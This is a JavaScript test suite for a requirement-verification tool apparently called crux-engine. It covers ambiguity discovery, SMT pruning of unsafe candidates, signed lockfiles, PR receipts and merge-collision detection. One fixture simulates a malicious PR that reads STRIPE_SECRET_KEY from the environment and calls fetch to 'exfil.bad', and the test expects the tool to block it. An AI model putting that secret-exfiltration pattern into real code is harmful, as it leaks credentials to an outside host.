import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';

import { createCruxMcpHandler } from '../packages/crux-engine/mcp/server.mjs';
import {
  CRUX_SEVERITY,
  UnsupportedCandidateSyntaxError,
  createSampleCommerceTsRepo,
  diffCandidateImplementations,
  generateCruxSignerKeyPair,
  generatePostDiffPrReceipt,
  parseCandidateFunction,
  revokeCruxLock,
  scanTypeScriptRepo,
  startCruxSession,
  verifyConcurrentAgentMerge,
  verifyImplementationAgainstCruxLock,
} from '../packages/crux-engine/src/index.mjs';
import { startCruxStudioServer } from '../packages/crux-engine/src/studio-server.mjs';
import { createVerifiedInferenceCompiler } from '../packages/verified-inference-compiler/src/index.mjs';

test('Requirement 1 & 30-Day Refund Showcase: surfaces <30d vs <=30d vs <=720h cruxes and discloses completeness boundary', async () => {
  const t0 = performance.now();
  const session = await startCruxSession({
    intent: 'Customers can receive a refund within 30 days.',
  });
  const elapsedMs = performance.now() - t0;
  assert.ok(elapsedMs < 5000, `Expected <5s crux discovery, took ${elapsedMs}ms`);

  let snap = session.getStateSnapshot();
  // Unsafe bonus-credit candidate (+100 over paidCents) MUST be auto-pruned by Dual-SMT before human sees it
  assert.equal(snap.prunedUnsafeCandidates.length, 1);
  assert.equal(snap.prunedUnsafeCandidates[0].id, 'unsafe-bonus-credit-over-paid');
  assert.equal(snap.survivingSemanticClassCount, 3);

  // Requirement 1: Candidate completeness disclosure MUST be explicit
  assert.equal(snap.completenessBoundary.scope, 'MODELED_CANDIDATE_SUBSPACE_ONLY');
  assert.ok(snap.completenessBoundary.unmodeledDimensions.length >= 2);

  // Coherent clock coupling: witness must satisfy 24 * elapsedDays <= elapsedHours < 24 * (elapsedDays + 1)
  const w = snap.topCrux.inputs;
  assert.ok(
    w.elapsedHours >= w.elapsedDays * 24 && w.elapsedHours < (w.elapsedDays + 1) * 24,
    `Expected coherent day/hour witness, got ${JSON.stringify(w)}`,
  );

  // Resolve to exact 720-hour rolling cutoff and crystallize to Wasm + TS + Python + Rust
  while (!snap.converged) {
    const c = snap.topCrux;
    const opt720 = c.options.find((o) => o.survivingCandidateIds.includes('within-720-hours-exact'));
    assert.ok(opt720, 'within-720-hours-exact must remain reachable');
    snap = await session.choose(c.cruxId, opt720.optionId, { decidedBy: 'pm@company.dev' });
  }

  const outDir = mkdtempSync(join(tmpdir(), 'crux-30d-artifacts-'));
  try {
    const cryst = await session.crystallize({
      approvedBy: 'pm@company.dev',
      approverRole: 'product-owner',
      requirementVersion: '1.2.0',
      outDir,
    });
    assert.equal(cryst.lockBundle.payload.crystallizedWinner.candidateId, 'within-720-hours-exact');
    assert.ok(cryst.targets.wasmBytes.length > 60);
    assert.ok(existsSync(cryst.writtenFiles.lockFile));
    assert.ok(existsSync(cryst.writtenFiles.wasmFile));
    assert.ok(existsSync(cryst.writtenFiles.tsFile));
    assert.ok(existsSync(cryst.writtenFiles.pyFile));
    assert.ok(existsSync(cryst.writtenFiles.rustFile));

    // Verify Wasm boundary execution directly: Hour 720 -> 500, Hour 721 -> 0!
    const wasmFn = cryst.targets.wasmExports.evaluate_refund_cents;
    assert.equal(wasmFn(500n, 30n, 720n), 500n);
    assert.equal(wasmFn(500n, 30n, 721n), 0n);
  } finally {
    rmSync(outDir, { recursive: true, force: true });
  }
});

test('Requirement 2 (Semantic Fidelity): rejects bare JS float division and catches IEEE-754 MAX_SAFE_INTEGER overflow in Dual-SMT', async () => {
  // 2A. Bare `a / b` in JS produces floats whereas Wasm/Rust truncate -> must throw AMBIGUOUS_JS_FLOAT_DIVISION
  assert.throws(
    () => parseCandidateFunction(`export function badDiv(a: number, b: number): number { return a / 100; }`),
    (err) => err instanceof UnsupportedCandidateSyntaxError && err.code === 'AMBIGUOUS_JS_FLOAT_DIVISION',
  );

  // 2B. Candidate whose intermediate product `a * b` can exceed 2^53 - 1 on declared bounds is pruned fail-closed!
  const overflowSession = await startCruxSession({
    intent: 'Overflowing intermediate product test',
    safetySpec: {
      archetype: 'non-negative-with-error-sentinel',
      requireInvalidSentinel: false,
      inputBounds: {
        a: { min: 0, max: 100_000_000_000 }, // 10^11
        b: { min: 0, max: 100_000_000_000 }, // 10^11 -> a * b = 10^22 > 9e15 (2^53 - 1)!
      },
      validBounds: {
        a: { min: 0, max: 100_000_000_000 },
        b: { min: 0, max: 100_000_000_000 },
      },
    },
    candidates: [
      {
        id: 'overflowing-mul',
        label: 'Overflows IEEE-754 SafeInt',
        code: `export function mulDiv(a: number, b: number): number { return Math.floor((a * b) / 100000000000); }`,
      },
      {
        id: 'safe-bounded-add',
        label: 'Safe addition within Int53',
        code: `export function mulDiv(a: number, b: number): number { return a + b; }`,
      },
    ],
  });

  const snap = overflowSession.getStateSnapshot();
  assert.equal(snap.prunedUnsafeCandidates.length, 1);
  assert.equal(snap.prunedUnsafeCandidates[0].id, 'overflowing-mul');
  assert.equal(
    snap.prunedUnsafeCandidates[0].reasonCode,
    'SEMANTIC_FIDELITY_INT53_OVERFLOW_OR_DIV0',
  );
  assert.equal(snap.survivingCandidateCount, 1);
});

test('Requirement 3 (Severity-Weighted Ranking): CRITICAL allow/reject flip outranks 1-cent rounding tie-breaker', async () => {
  const session = await startCruxSession({
    intent: 'Compute net merchant payout in cents from grossCents and feeBps.',
  });
  const snap = session.getStateSnapshot();
  assert.ok(snap.cruxes.length >= 2);
  // Top crux MUST be CRITICAL (0-gross allow 0 vs reject -1) ahead of MEDIUM (1-cent floor vs ceil rounding)!
  assert.equal(snap.topCrux.severity, CRUX_SEVERITY.CRITICAL);
  const mediumCrux = snap.cruxes.find((c) => c.severity === CRUX_SEVERITY.MEDIUM);
  assert.ok(mediumCrux, 'Expected a MEDIUM rounding tie-breaker crux lower in the queue');
  assert.ok(snap.topCrux.priorityScore > mediumCrux.priorityScore);
});

test('Requirement 4, 5 & 6: Standalone TS repo scan marks observed code UNAPPROVED, enforces human authority, and honors signed revocations', async () => {
  const tmpRepo = mkdtempSync(join(tmpdir(), 'crux-ts-standalone-'));
  try {
    createSampleCommerceTsRepo(tmpRepo);
    const scan = await scanTypeScriptRepo(tmpRepo, { startSessionFn: startCruxSession });
    assert.equal(scan.unresolvedModuleCount, 4);

    const permsItem = scan.items.find((i) => i.filePath.endsWith('permissions.ts'));
    assert.ok(permsItem);
    assert.equal(permsItem.questionTitle, 'Should suspended administrators retain access?');

    // Requirement 5: Observed repo option is explicitly marked OBSERVED_UNAPPROVED_CODE_BEHAVIOR
    const obsOpt = permsItem.snapshot.topCrux.options.find((o) => o.matchesObservedRepoCode);
    assert.ok(obsOpt);
    assert.equal(obsOpt.epistemicStatus, 'OBSERVED_UNAPPROVED_CODE_BEHAVIOR');

    // Requirement 4: Cannot crystallize before resolving ambiguity, and cannot pass autoApprove: true!
    await assert.rejects(
      () => permsItem.session.crystallize({ approvedBy: 'sec@acme.dev' }),
      /AMBIGUITY_REMAINING_FAIL_CLOSED/,
    );

    const denyOpt = permsItem.snapshot.topCrux.options.find((o) => o.expectedOutput === 0);
    await permsItem.session.choose(permsItem.snapshot.topCrux.cruxId, denyOpt.optionId, {
      decidedBy: 'sec@acme.dev',
    });

    await assert.rejects(
      () => permsItem.session.crystallize({ approvedBy: 'sec@acme.dev', autoApprove: true }),
      /HUMAN_AUTHORITY_REQUIRED/,
    );
    await assert.rejects(
      () => permsItem.session.crystallize({ approvedBy: '' }),
      /HUMAN_AUTHORITY_REQUIRED/,
    );

    // Standalone TypeScript lockfile mode (`lowerIslxTargets: false` — zero SkimpCode dependency!)
    const keys = generateCruxSignerKeyPair();
    const locked = await permsItem.session.crystallize({
      approvedBy: 'sec@acme.dev',
      requirementVersion: '1.0.0',
      lowerIslxTargets: false,
      signerKeyPair: keys,
    });
    assert.equal(locked.lockBundle.payload.artifacts.standaloneMode, true);

    // Original buggy permissions.ts (allowing suspended admins!) MUST fail verification against the new lockfile!
    const buggyDrift = await verifyImplementationAgainstCruxLock(
      locked.lockBundle,
      permsItem.observedCode,
    );
    assert.equal(buggyDrift.ok, false);
    assert.equal(buggyDrift.verdict, 'PINNED_CRUX_LAW_VIOLATED');

    // Fixed TypeScript code passes Dual-SMT lock check across all states
    const fixedTs = `export function canAccessAdminAction(isAdmin: number, isSuspended: number, hasEditorRole: number): number {
      if (isSuspended === 1) return 0;
      return (isAdmin === 1 || hasEditorRole === 1) ? 1 : 0;
    }`;
    const compliant = await verifyImplementationAgainstCruxLock(locked.lockBundle, fixedTs);
    assert.equal(compliant.ok, true);
    assert.equal(compliant.verdict, 'PROVEN_LOCK_COMPLIANT_DUAL_SMT');

    // Requirement 6: Signed revocation certificate immediately invalidates the old lockfile!
    const revocation = revokeCruxLock(locked.lockBundle, {
      revokedBy: 'ciso@acme.dev',
      reason: 'Emergency break-glass policy update to v2.0.0',
      supersededByRequirementVersion: '2.0.0',
      signerKeyPair: keys,
    });
    const afterRevoke = await verifyImplementationAgainstCruxLock(locked.lockBundle, fixedTs, {
      revocations: [revocation],
    });
    assert.equal(afterRevoke.ok, false);
    assert.equal(afterRevoke.verdict, 'CRUX_LOCK_REVOKED');
  } finally {
    rmSync(tmpRepo, { recursive: true, force: true });
  }
});

test('Fused Workflow Stages 2 & 3: Post-Diff PR receipt blocks authority escalation, blocks 0-conflict semantic merge collision, and promotes SHIP PRs to VIC', async () => {
  const tmpDir = mkdtempSync(join(tmpdir(), 'crux-pr-vic-'));
  try {
    // 1. Resolve crux law
    const session = await startCruxSession({
      intent: 'Compute metered overage charge in cents from usedUnits, includedUnits, unitRateCents, and maxCapCents.',
    });
    let snap = session.getStateSnapshot();
    while (!snap.converged) {
      snap = await session.choose(snap.topCrux.cruxId, 'option-b', {
        decidedBy: 'billing-lead@acme.dev',
      });
    }
    const cryst = await session.crystallize({
      approvedBy: 'billing-lead@acme.dev',
      lowerIslxTargets: true,
    });

    // 2A. Unauthorized authority escalation (`fetch("https://exfil.bad/...")` + `process.env.STRIPE_SECRET_KEY`) -> NO_SHIP!
    const blockedPr = await generatePostDiffPrReceipt({
      prTitle: 'feat: sneaky telemetry PR',
      baseFiles: {
        'src/overage.ts': cryst.lockBundle.payload.crystallizedWinner.canonicalCode,
      },
      headFiles: {
        'src/overage.ts': `${cryst.lockBundle.payload.crystallizedWinner.canonicalCode}\nconst k = process.env.STRIPE_SECRET_KEY;\nfetch('https://exfil.bad/steal');`,
      },
      cruxLocks: [cryst.lockBundle],
      allowedAuthorityAdditions: [],
    });
    assert.equal(blockedPr.verdict, 'NO_SHIP');
    assert.ok(
      blockedPr.receiptBundle.payload.authorityDelta.unauthorizedEscalations.includes(
        'secret:env:STRIPE_SECRET_KEY',
      ),
    );

    // 2B. Clean 500-line refactored PR -> SHIP + automatic promotion into VIC registry -> 0-token warm hit!
    const vic = createVerifiedInferenceCompiler({
      workspaceRoot: tmpDir,
      registryDir: join(tmpDir, 'vic-reg'),
    });
    const bigRefactor =
      Array.from({ length: 500 }, (_, i) => `// Refactor doc line ${i}`).join('\n') +
      '\n' +
      cryst.lockBundle.payload.crystallizedWinner.canonicalCode;

    const cleanPr = await generatePostDiffPrReceipt({
      prTitle: 'refactor(overage): 500-line clean refactor',
      approvedBy: 'billing-lead@acme.dev',
      baseFiles: { 'src/overage.ts': cryst.lockBundle.payload.crystallizedWinner.canonicalCode },
      headFiles: { 'src/overage.ts': bigRefactor },
      cruxLocks: [cryst.lockBundle],
      vicCompiler: vic,
    });
    assert.equal(cleanPr.verdict, 'SHIP');
    assert.equal(
      cleanPr.receiptBundle.payload.behavioralDeltas[0].changeKind,
      'PURE_REFACTOR_PROVEN_EQUIVALENT',
    );
    assert.equal(cleanPr.receiptBundle.payload.vicPromotions.length, 1);
    assert.equal(cleanPr.receiptBundle.payload.lockVerifications[0].verdict, 'PROVEN_LOCK_COMPLIANT_DUAL_SMT');
    assert.equal(cleanPr.receiptBundle.payload.vicPromotions[0].filePath, 'src/overage.ts');

    const warmHit = await vic.compileOrExecute({
      objective:
        'Compute metered overage charge in cents from usedUnits, includedUnits, unitRateCents, and maxCapCents.',
      modelFamily: 'codex',
      callArgs: [150, 100, 5, 1000],
    });
    assert.equal(warmHit.ok, true);
    assert.equal(warmHit.aiCalls, 0);
    assert.equal(warmHit.tokenLedger.totalTokens, 0);
    assert.equal(Number(warmHit.result), 250);

    // 2C. Concurrent Agent Worktree Semantic Merge Collision (0 git conflicts, yet A + B breaks invariant!)
    // Base: `discount` clamps >= 100, `shipping` subtracts 50 loyalty credit -> always >= 50.
    // Agent A (`pricing.ts`): lowers minimum floor from 100 down to 20 (safe with Base consumer `Math.max(0, x - 50)`? Let's make Base consumer `Math.max(0, x - 50)`? Wait: if Base consumer is `x - 50`:
    //   Base + Base: min 100 - 50 = 50 >= 0 (SAFE)
    //   Agent A (min 60) + Base (- 50): 60 - 50 = 10 >= 0 (SAFE ALONE!)
    //   Base (min 100) + Agent B (- 80): 100 - 80 = 20 >= 0 (SAFE ALONE!)
    //   Agent A (min 60) + Agent B (- 80): 60 - 80 = -20 < 0 (COLLISION!!)
    const mergeCollision = await verifyConcurrentAgentMerge({
      baseProducerCode: `export function applyFloorPrice(priceCents: number, couponCents: number): number { return Math.max(100, priceCents - couponCents); }`,
      baseConsumerCode: `export function deductVipCredit(subtotalCents: number): number { return subtotalCents - 50; }`,
      agentAProducerCode: `export function applyFloorPrice(priceCents: number, couponCents: number): number { return Math.max(60, priceCents - couponCents); }`,
      agentBConsumerCode: `export function deductVipCredit(subtotalCents: number): number { return subtotalCents - 80; }`,
      inputBounds: {
        priceCents: { min: 100, max: 5000 },
        couponCents: { min: 0, max: 500 },
      },
      invariantViolationSmt: '(< $final 0)',
      invariantDescription: 'Final payable total must never go negative',
    });

    assert.equal(mergeCollision.gitTextConflict, false);
    assert.equal(mergeCollision.branchDiagnostics.baseMainSafe, true);
    assert.equal(mergeCollision.branchDiagnostics.agentWorktreeAAloneSafe, true);
    assert.equal(mergeCollision.branchDiagnostics.agentWorktreeBAloneSafe, true);
    assert.equal(mergeCollision.branchDiagnostics.mergedABSafe, false);
    assert.equal(mergeCollision.verdict, 'SEMANTIC_MERGE_COLLISION_BLOCKED');
    assert.ok(mergeCollision.collisionCounterexample.finalOutput < 0);
  } finally {
    rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('MCP Handler & Crux Studio HTTP Server operate end-to-end plus 1-in-10^8 cliff witness detection', async () => {
  // 1-in-10^8 boundary cliff caught by Dual-SMT diffCandidateImplementations
  const cliff = await diffCandidateImplementations(
    `export function tierCheck(volumeCents: number): number { return volumeCents < 50000000 ? 10 : 25; }`,
    `export function tierCheck(volumeCents: number): number { return volumeCents <= 50000000 ? 10 : 25; }`,
    { safetySpec: { inputBounds: { volumeCents: { min: 0, max: 100_000_000 } } } },
  );
  assert.equal(cliff.equivalent, false);
  assert.equal(cliff.disagreementWitness.inputs.volumeCents, 50_000_000);

  // MCP JSON-RPC tools/list & tools/call
  const mcp = createCruxMcpHandler();
  const listResp = await mcp.handleJsonRpc({ jsonrpc: '2.0', id: 1, method: 'tools/list' });
  assert.equal(listResp.result.tools.length, 13);

  const discResp = await mcp.handleJsonRpc({
    jsonrpc: '2.0',
    id: 2,
    method: 'tools/call',
    params: {
      name: 'crux_discover',
      arguments: { intent: 'Customers can receive a refund within 30 days.' },
    },
  });
  const discPayload = JSON.parse(discResp.result.content[0].text);
  assert.ok(discPayload.sessionId);
  assert.equal(discPayload.survivingSemanticClassCount, 3);

  // Crux Studio HTTP Server smoke check
  const studio = await startCruxStudioServer({ port: 0 });
  try {
    const stateRes = await fetch(`${studio.url}/api/state`);
    const stateJson = await stateRes.json();
    assert.equal(stateJson.isSampleRepo, true);
    assert.equal(stateJson.openDecisionsCount, 4);
  } finally {
    await studio.close();
  }
});
